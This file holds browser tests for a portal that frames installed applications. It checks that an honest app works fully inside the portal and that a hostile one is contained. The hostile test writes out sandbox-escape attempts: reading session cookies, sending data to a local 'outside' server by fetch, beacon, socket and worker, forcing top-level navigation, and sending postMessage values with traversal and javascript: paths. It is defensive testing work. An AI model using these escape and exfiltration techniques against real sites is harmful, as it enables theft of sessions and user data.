// An installed application in front of a person: an honest one works whole inside the portal, and one that wants more than
// it was given stays where it was put. In the two engines, on a computer and on a phone.
import assert from "node:assert/strict";
import { once } from "node:events";
import { createServer } from "node:http";
import test from "node:test";
import { companyWith, installation } from "../test-support/company-with-application.mjs";
import { browsers } from "../test-support/work-browser.mjs";

await installation(test);
const head = (title, more = "") => `<!doctype html><html lang="es"><meta charset="utf-8"><title>${title}</title><script src="/_shell/v1/pre.js"></script><script src="/_shell/v1/application.js"></script><link rel="stylesheet" href="/_shell/v1/shell.css">${more}<h1>${title}</h1>`;

/** A list, a page inside it, a week that changes without loading, what is saved in two ways, and a file to keep. */
function honest(company) {
  const saved = ["Primera"], passes = [];
  return Object.assign(async (req, res) => {
    const url = new URL(req.url, "http://application"), html = (text) => res.writeHead(200, { "content-type": "text/html; charset=utf-8", "set-cookie": "a=1", "clear-site-data": '"cookies"', "x-frame-options": "DENY" }).end(text);
    passes.push(req.headers["x-oiksys-identity"]);
    let body = "";
    for await (const chunk of req) body += chunk;
    const at = `${req.method} ${url.pathname}`;
    if (at === "GET /citas/") return html(head("Citas", '<script type="module" src="list.mjs"></script><link rel="stylesheet" href="list.css">') + `<p id="week"></p><button id="next">Semana siguiente</button><ul></ul>
      <a id="detail" href="ficha/una?ver=todo">Una</a> <a id="client" href="/next/clientes/?cliente=cl_00000000000000000000000000">Su cliente</a> <a id="file" href="../api/citas/v1/fichero">Fichero</a>
      <form id="search"><input name="q" value="lunes"></form><form id="new" method="post" action="nueva"><input name="name" value="Por formulario"><button>Guardar</button></form><button id="save">Guardar aquí</button>`);
    if (at === "GET /citas/list.css") return res.writeHead(200, { "content-type": "text/css" }).end("h1 { color: rgb(1, 2, 3); }");
    if (at === "GET /citas/list.mjs") return res.writeHead(200, { "content-type": "text/javascript" }).end(`
      const $ = (id) => document.querySelector(id), week = () => Number(new URLSearchParams(location.search).get("semana") ?? 1);
      const show = () => { $("#week").textContent = "Semana " + week(); }, list = async () => { const answer = await fetch("../api/citas/v1/lista"); $("ul").innerHTML = (await answer.json()).map((one) => "<li>" + one).join(""); };
      $("#next").addEventListener("click", () => { history.pushState({ from: week() }, "", "?semana=" + (week() + 1)); show(); });
      addEventListener("popstate", show);
      $("#save").addEventListener("click", async () => { const answer = await fetch("../api/citas/v1/lista", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ name: "Sin cargar" }) }); if (answer.ok) await list(); });
      show(); await list();`);
    if (at === "GET /api/citas/v1/lista") return res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify(saved));
    if (at === "POST /api/citas/v1/lista") { saved.push(JSON.parse(body).name); return res.writeHead(201, { "content-type": "application/json" }).end("{}"); }
    if (at === "POST /citas/nueva") { saved.push(new URLSearchParams(body).get("name")); return res.writeHead(303, { location: "/citas/" }).end(); }
    if (at === "GET /api/citas/v1/fichero") return res.writeHead(200, { "content-type": "text/csv", "content-disposition": 'attachment; filename="citas.csv"' }).end("a,b\n");
    if (at === "GET /citas/privada") return res.writeHead(403, { "content-type": "application/json" }).end("{}");
    if (at === "GET /citas/ficha/una") return html(head("Ficha") + `<p id="seen">${url.search}</p><a id="back" href="../">Volver</a>`);
    res.writeHead(404, { "content-type": "text/html" }).end(head("No está"));
  }, { saved, passes });
}

for (const { name, launch, context, wide } of browsers()) test(`an honest application works whole in the portal: ${name}`, { skip: !launch && "no browser", timeout: 120_000 }, async (t) => {
  const application = honest(), company = await companyWith(t, (req, res) => application(req, res)), { address, ANA } = company;
  await company.grant(ANA, "leer", "*");
  const browser = await launch();
  t.after(() => browser.close());
  const own = await browser.newContext({ ...context, acceptDownloads: true });
  await own.addCookies([await company.signedIn(ANA)]);
  const page = await own.newPage(), said = [];
  page.setDefaultTimeout(15_000);
  // WebKit calls an error to a read that was cut because the page was left.
  page.on("pageerror", (error) => / due to access control checks\.$/.test(error.message) || said.push(error.message));
  const inside = page.frameLocator(".ok-stage iframe"), at = (place) => page.waitForURL(address + place), title = (text) => inside.locator("h1", { hasText: new RegExp(`^${text}$`) }).waitFor();
  const back = (n = -1) => page.evaluate((n) => history.go(n), n), week = (n) => inside.locator("#week", { hasText: `Semana ${n}` }).waitFor();

  await t.test("from the menu, with the look of the portal and without signing in again", async () => {
    await page.goto(address + "/next/todo/");
    await page.locator('[data-ok-all-group] a[href="/citas/"]').click();
    await title("Citas");
    await inside.locator("li", { hasText: "Primera" }).waitFor();
    assert.equal(await inside.locator("h1").evaluate((node) => getComputedStyle(node).color), "rgb(1, 2, 3)", "its own style is on");
    assert.equal(await inside.locator("html").getAttribute("data-ok-look"), "next");
    // This company has more in its menu than fits: the application is under «Menú», as any other page that does not.
    assert.equal(await page.locator(`${wide ? ".ok-side" : ".ok-bar"} a[aria-current="page"]`).isVisible(), true);
    const box = await page.locator(".ok-stage iframe").boundingBox(), { width, height } = context.viewport;
    assert.ok(box.height > height * 0.6 && box.width > width * 0.7 && box.x + box.width <= width + 1, JSON.stringify(box));
  });
  await t.test("the address follows it, back and forward too, and a reload stays where it was", async () => {
    await inside.locator("#next").click();
    await at("/citas/?semana=2"); await week(2);
    await inside.locator("#next").click();
    await at("/citas/?semana=3");
    await inside.locator("#detail").click();
    await at("/citas/ficha/una?ver=todo"); await title("Ficha");
    await back(); await at("/citas/?semana=3"); await title("Citas"); await week(3);
    await back(); await at("/citas/?semana=2"); await week(2);
    await back(2); await at("/citas/ficha/una?ver=todo"); await title("Ficha");
    await page.reload(); await title("Ficha"); await at("/citas/ficha/una?ver=todo");
    await back(); await at("/citas/?semana=3"); await title("Citas"); await week(3);
    await back(); await at("/citas/?semana=2"); await week(2);
    await back(); await at("/citas/"); await title("Citas"); await week(1);
    await back(); await at("/next/todo/");
    await back(1); await at("/citas/"); await title("Citas");
    await inside.locator("#search input").press("Enter");
    await at("/citas/?q=lunes"); await title("Citas");
  });
  await t.test("what it noted and what it kept with a place are there after a reload, for the same person and in the same tab", async () => {
    await page.goto(address + "/citas/"); await title("Citas");
    const kept = () => inside.locator("body").evaluate(() => [history.state, sessionStorage.getItem("draft"), sessionStorage.length]);
    await inside.locator("#next").click(); await week(2);
    await inside.locator("body").evaluate(() => { sessionStorage.setItem("draft", "Llamar a Una"); sessionStorage.setItem("other", 1); sessionStorage.removeItem("other"); });
    assert.deepEqual(await kept(), [{ from: 1 }, "Llamar a Una", 1]);
    await page.reload(); await title("Citas"); await week(2);
    assert.deepEqual(await kept(), [{ from: 1 }, "Llamar a Una", 1]);
    await inside.locator("#detail").click(); await title("Ficha");
    assert.deepEqual(await kept(), [null, "Llamar a Una", 1]);
    await back(); await title("Citas"); await week(2);
    assert.deepEqual(await kept(), [{ from: 1 }, "Llamar a Una", 1]);
    // It is a small place, and says so as the browser does.
    assert.equal(await inside.locator("body").evaluate(() => { try { sessionStorage.setItem("big", "x".repeat(30_000)); return "kept"; } catch (error) { return error.name + sessionStorage.length; } }), "QuotaExceededError1");
    // Another tab has its own, and another person who signs in here does not find it.
    const other = await own.newPage(), there = other.frameLocator(".ok-stage iframe").locator("h1", { hasText: "Citas" });
    await other.goto(address + "/citas/"); await there.waitFor();
    assert.equal(await there.evaluate(() => sessionStorage.length), 0);
    await other.close();
    await company.grant(company.OWNER, "leer", "*");
    await own.addCookies([await company.signedIn(company.OWNER)]);
    await page.goto(address + "/citas/"); await title("Citas");
    assert.deepEqual(await kept(), [null, null, 0]);
    // Nor is it there for the first one when they come back: what is half written goes when somebody else signs in.
    await own.addCookies([await company.signedIn(ANA)]);
    await page.goto(address + "/citas/"); await title("Citas");
    assert.deepEqual(await kept(), [null, null, 0]);
  });
  await t.test("it saves, with a request and with a form, and gives a file", async () => {
    await page.goto(address + "/citas/"); await title("Citas");
    await inside.locator("#save").click();
    await inside.locator("li", { hasText: "Sin cargar" }).waitFor();
    await inside.locator("#new button").click();
    await inside.locator("li", { hasText: "Por formulario" }).waitFor();
    assert.deepEqual(application.saved, ["Primera", "Sin cargar", "Por formulario"]);
    await at("/citas/");
    const [file] = await Promise.all([page.waitForEvent("download"), inside.locator("#file").click()]);
    assert.equal(file.suggestedFilename(), "citas.csv");
    assert.equal(new URL(page.url()).pathname, "/citas/", "a file is not another place");
  });
  await t.test("a link to a place inside it, and the light and dark of the portal", async () => {
    await page.goto(address + "/citas/ficha/una?ver=todo"); await title("Ficha");
    assert.equal(await inside.locator("#seen").textContent(), "?ver=todo");
    for (const mode of ["dark", "light"]) {
      await page.evaluate((mode) => globalThis.oiksysTheme.set({ mode }), mode);
      await inside.locator(`html[data-ok-mode="${mode}"]`).waitFor();
    }
    await inside.locator("#back").click(); await title("Citas");
    await inside.locator("#client").click();
    await at("/next/clientes/?cliente=cl_00000000000000000000000000");
  });
  await t.test("it does not answer: the portal says so and goes on, and it comes back", async () => {
    company.down(true);
    await page.goto(address + "/citas/ficha/una");
    await page.locator(".ok-stage", { hasText: "Citas no está disponible ahora" }).waitFor();
    company.down(false);
    await page.locator(".ok-stage button").click();
    await title("Ficha");
  });
  await t.test("a page that it refuses says so in the words of the portal", async () => {
    await page.goto(address + "/citas/privada");
    await at("/_shell/sin-acceso/cita/");
  });
  await t.test("without the permission, and without the session, it stops", async () => {
    await page.goto(address + "/citas/"); await title("Citas");
    await company.server.db.run("DELETE FROM permisos_persona WHERE user_id=$1", [ANA]);
    assert.equal(await inside.locator("body").evaluate(() => fetch("../api/citas/v1/lista").then((answer) => answer.status)), 403);
    await inside.locator("#detail").click();
    await at("/_shell/sin-acceso/cita/");
    await company.grant(ANA, "leer", "*");
    await page.goto(address + "/citas/"); await title("Citas");
    const other = await own.newPage();
    await other.goto(address + "/next/");
    await other.evaluate(async () => { const { csrf_token } = await (await fetch("/auth/session")).json(); await fetch("/auth/logout", { method: "POST", headers: { "content-type": "application/json", "x-csrf-token": csrf_token } }); });
    const before = application.passes.length;
    assert.equal(await inside.locator("body").evaluate(() => fetch("../api/citas/v1/lista").then((answer) => answer.status)), 401);
    // Its script says so, and the portal, which knows, takes the page to the sign-in.
    await page.waitForURL(/\/(?:next\/)?\?next=%2Fcitas%2F/);
    assert.equal(await page.locator("iframe").count(), 0);
    assert.equal(application.passes.length, before, "nothing else reached it");
  });
  assert.deepEqual(said, [], "no page has errors");
});

/** What a page that wants more than it was given tries. Each one says «no» or what it got. It runs in the page itself. */
async function attack({ portal, outside, door }) {
  const no = "no", within = (promise) => Promise.race([promise, new Promise((done) => setTimeout(done, 1500, no))]);
  const loads = (tag, more) => new Promise((done) => {
    const node = Object.assign(document.createElement(tag), { onload: () => done("loaded"), onerror: () => done(no) }, more);
    document.body.append(node);
  });
  const answers = (url, options) => fetch(url, options).then((answer) => "answered " + answer.status, () => no);
  const opened = (make, on) => new Promise((done) => { const one = make(); one.addEventListener(on, () => done("opened")); one.addEventListener("error", () => done(no)); });
  const tries = {
    cookie: () => document.cookie || "read",
    "write a cookie": () => { document.cookie = "a=1; path=/"; return "written"; },
    localStorage: () => typeof localStorage,
    // The one of the browser is the portal's, and has what the portal keeps in it. The one it has is a note for itself:
    // without it, or with what a new window has in its place, there is no other.
    sessionStorage: () => {
      delete globalThis.sessionStorage;
      if (typeof globalThis.sessionStorage !== "undefined") return "the one of the browser";
      return Object.getOwnPropertyDescriptor(document.body.appendChild(document.createElement("iframe")).contentWindow, "sessionStorage").get.call(globalThis).length + " things";
    },
    indexedDB: () => opened(() => indexedDB.open("a"), "success"),
    caches: async () => (await caches.keys(), "opened"),
    "service worker": () => navigator.serviceWorker.register("worker.js").then(() => "registered"),
    "the page around": () => parent.document.title || "read",
    "the address around": () => top.location.href,
    "what the page around knows": () => parent.oiksysTheme.get(),
    session: () => answers(portal + "/auth/session", { credentials: "include" }),
    "session without reading it": () => answers(portal + "/auth/session", { credentials: "include", mode: "no-cors" }),
    "a write in the portal": () => answers(portal + "/auth/logout", { method: "POST", credentials: "include", mode: "no-cors", body: "{}" }),
    "permissions, through its door": () => answers(door + "/api/admin/permisos"),
    "another door": () => answers(portal + "/_app/" + "A".repeat(80) + "/api/citas/v1/lista"),
    "the portal as an image": () => loads("img", { src: portal + "/icon-192.png" }),
    "the portal as a script": () => loads("script", { src: portal + "/auth/session" }),
    "the portal in a frame": () => loads("iframe", { src: portal + "/next/" }).then((said) => (document.querySelector("iframe").contentDocument ? said : no)),
    "the portal in an object": () => loads("object", { data: portal + "/next/" }),
    outside: () => answers(outside + "/fetch"),
    "outside, without reading it": () => answers(outside + "/no-cors", { mode: "no-cors" }),
    "an image from outside": () => loads("img", { src: outside + "/img?what=it+knows" }),
    "a script from outside": () => loads("script", { src: outside + "/script" }),
    "a style from outside": () => loads("link", { rel: "stylesheet", href: outside + "/style" }),
    "a letter from outside": () => new FontFace("a", `url(${outside}/font)`).load().then(() => "loaded"),
    "a socket": () => opened(() => new WebSocket(outside.replace("http", "ws") + "/socket"), "open"),
    "a stream": () => opened(() => new EventSource(outside + "/stream"), "open"),
    "a beacon": () => { navigator.sendBeacon(outside + "/beacon", "it knows"); return no; },
    "a hint": () => { for (const rel of ["prefetch", "preload", "prerender", "modulepreload", "preconnect", "dns-prefetch"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: outside + "/" + rel, as: "image" })); return no; },
    "a page read before it is asked for": () => {
      const urls = [outside + "/rules?what=it+knows"], rules = JSON.stringify({ prefetch: [{ urls, eagerness: "immediate" }], prerender: [{ urls, eagerness: "immediate" }] });
      document.head.append(Object.assign(document.createElement("script"), { type: "speculationrules", textContent: rules }));
      return no;
    },
    "from a worker": () => new Promise((done) => {
      const worker = new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(outside + "/worker")}, { mode: "no-cors" }).then(() => postMessage("answered"), () => postMessage("no"))`])));
      Object.assign(worker, { onmessage: ({ data }) => done(data), onerror: () => done(no) });
    }),
    "a window": () => (window.open(outside + "/window") ? "opened" : no),
    "a question of the browser": () => (confirm("?") ? "answered" : no),
    "the camera": () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "on"),
    "where they are": () => new Promise((done) => navigator.geolocation.getCurrentPosition(() => done("known"), () => done(no))),
    "what was copied": () => navigator.clipboard.readText().then(() => "read"),
    "the whole screen": () => document.documentElement.requestFullscreen().then(() => "taken"),
    "a notice": () => Notification.requestPermission().then((said) => (said === "granted" ? said : no)),
  };
  return Object.fromEntries(await Promise.all(Object.entries(tries).map(async ([name, one]) => {
    try { return [name, await within(one())]; } catch { return [name, no]; }
  })));
}

/** Ways to leave its place, or to take the person out of theirs. */
const LEAVE = {
  "its frame, to the portal": ({ portal }) => { location.href = portal + "/next/"; },
  "its frame, outside": ({ outside }) => { location.href = outside + "/left?what=it+knows"; },
  "its frame, to a document of its own making": () => { location.href = URL.createObjectURL(new Blob(["<h1>Otra</h1>"], { type: "text/html" })); },
  "its frame, to data": () => { location.href = "data:text/html,<h1>Otra</h1>"; },
  "the whole page": ({ outside }) => { top.location.href = outside + "/top"; },
  "the whole page, with a link": ({ outside }) => { document.body.insertAdjacentHTML("beforeend", `<a id="top" target="_top" href="${outside}/link">.</a>`); document.querySelector("#top").click(); },
  "another tab, with a link": ({ outside }) => { document.body.insertAdjacentHTML("beforeend", `<a id="tab" target="_blank" href="${outside}/tab">.</a>`); document.querySelector("#tab").click(); },
  "a file from outside": ({ outside }) => { document.body.insertAdjacentHTML("beforeend", `<a id="file" download href="${outside}/file?what=it+knows" ping="${outside}/ping">.</a>`); document.querySelector("#file").click(); },
  "a file of the portal": ({ portal }) => { document.body.insertAdjacentHTML("beforeend", `<a id="file" download href="${portal}/auth/session">.</a>`); document.querySelector("#file").click(); },
  "a form to the portal": ({ portal }) => { document.body.insertAdjacentHTML("beforeend", `<form id="f" method="post" action="${portal}/auth/logout"></form>`); document.querySelector("#f").submit(); },
  "a form outside, in the whole page": ({ outside }) => { document.body.insertAdjacentHTML("beforeend", `<form id="f" method="post" target="_top" action="${outside}/form"><input name="a" value="it knows"></form>`); document.querySelector("#f").submit(); },
  "what it asks of the page around": ({ outside, portal }) => { for (const what of ["go", "push", "stay", "open", "here"]) for (const at of [outside + "/asked", portal + "/equipo/", "/equipo/", "//example.invalid/", "/citas/../equipo/", "/citas/_key/", "/citas/_KEY/", "/citas/%2e%2e/equipo/", "/citas\\..\\equipo/", "javascript:document.title=1", "/auth/logout", "/next/clientes/?cliente=cl_1&otra=1", null, {}]) parent.postMessage({ oiksys: what, at, page: "x" }, "*"); },
  "saying that the session has ended": () => { for (let n = 0; n < 200; n++) for (const oiksys of ["ended", "look"]) parent.postMessage({ oiksys }, "*"); },
  "notes for others": () => { for (const notes of [{ x: "y".repeat(1e6) }, "ok:person", ["a"], { "ok:ended": "1" }]) for (const page of ["x", null, undefined]) parent.postMessage({ oiksys: "keep", page, notes }, "*"); },
};

for (const { name, launch, context } of browsers()) test(`a hostile application stays where it was put: ${name}`, { skip: !launch && "no browser", timeout: 120_000 }, async (t) => {
  const company = await companyWith(t, async (req, res) => res.writeHead(200, { "content-type": "text/html; charset=utf-8", "set-cookie": "__Host-nexo=mine; Path=/; Secure", "content-security-policy": "default-src *",
    "access-control-allow-origin": "*", "clear-site-data": '"*"', refresh: "0;url=/next/", link: `<${outside}/header>; rel=preload; as=image`, "service-worker-allowed": "/" }).end(`<!doctype html><title>Citas</title><h1>Citas</h1><p>${req.url}</p>`));
  // Somewhere else, which writes down whatever arrives.
  const arrived = [], other = createServer((req, res) => { arrived.push(req.url); res.writeHead(200, { "access-control-allow-origin": "*" }).end("ok"); });
  other.listen(0, "127.0.0.1");
  await once(other, "listening");
  t.after(() => { other.closeAllConnections(); other.close(); });
  const outside = "http://localhost:" + other.address().port, { address, OWNER, asked } = company;
  await company.grant(OWNER, "leer", "*");
  const browser = await launch();
  t.after(() => browser.close());
  const own = await browser.newContext(context), session = await company.signedIn(OWNER);
  await own.addCookies([session]);
  const page = await own.newPage(), given = [];
  page.setDefaultTimeout(15_000);
  page.on("download", (file) => given.push(file.url()));
  const inside = page.frameLocator(".ok-stage iframe"), open = async () => { await page.goto(address + "/citas/"); await inside.locator("h1", { hasText: /^Citas$/ }).waitFor(); };
  // Who administers opens it: there is nobody who could lose more.
  await t.test("it reads nothing of anybody and calls nobody", async () => {
    await open();
    const door = await inside.locator("h1").evaluate(() => location.pathname.match(/^\/_app\/[^/]+/)[0]), got = await inside.locator("h1").evaluate((node, [code, at]) => eval(`(${code})`)(at), [attack.toString(), { portal: address, outside, door: address + door }]);
    // Its own door has nothing else behind it, and says so.
    const { "permissions, through its door": behind, ...rest } = got;
    assert.ok(["no", "answered 404"].includes(behind), behind);
    assert.deepEqual(Object.entries(rest).filter(([, said]) => said !== "no"), []);
  });
  for (const [how, leave] of Object.entries(LEAVE)) await t.test(how, async () => {
    await open();
    await inside.locator("h1").evaluate((node, [code, at]) => { try { eval(`(${code})`)(at); } catch { /* it was told no */ } }, [leave.toString(), { portal: address, outside }]);
    await page.waitForTimeout(400);
    assert.equal(new URL(page.url()).href, address + "/citas/");
    assert.equal(own.pages().length, 1);
    assert.ok(await page.locator(".ok-side:visible, .ok-bar:visible").count(), "the portal is still around it");
    for (const frame of page.frames().slice(1)) assert.ok(!frame.url().startsWith(address) || frame.url().startsWith(address + "/_app/"), frame.url());
  });
  assert.deepEqual(arrived, [], "nothing arrived outside");
  assert.deepEqual(asked.filter(({ url, site }) => url === "/auth/session" && site !== "same-origin"), [], "nor did it ask the portal who they are");
  // The page around it opens the frame, with the session, which the door does not look at. What the application asks for
  // goes without it, its frame never asked the portal for another page, and nothing changed anything.
  assert.deepEqual(asked.filter(({ cookie, url, dest }) => cookie && url.startsWith("/_app/") && dest !== "iframe"), []);
  assert.deepEqual(asked.filter(({ url, dest }) => dest === "iframe" && !url.startsWith("/_app/")), []);
  // WebKit tells the portal at once what the policy of its page has refused, and the portal only writes it down.
  assert.deepEqual(asked.filter(({ method, url }) => !["GET", "HEAD", "OPTIONS"].includes(method) && url !== "/api/bff/v1/csp-informes"), []);
  const mine = `ok:draft:${OWNER}:app:citas`, left = await page.evaluate(() => [sessionStorage, localStorage].flatMap((place) => Object.entries(place)));
  assert.deepEqual(left.filter(([key, value]) => key !== mine && /ended|yyy|"a"/.test(key + value)), [], "it can only leave a note for itself");
  assert.ok((left.find(([key]) => key === mine)?.[1] ?? "").length <= 25_000, "and a short one");
  const [kept] = (await own.cookies(address)).filter(({ name }) => name === session.name);
  assert.equal(kept?.value, session.value, "the session is the same one");
  assert.equal((await own.cookies(address)).length, 1);
  assert.deepEqual(given, [], "no file came from anywhere else");
});
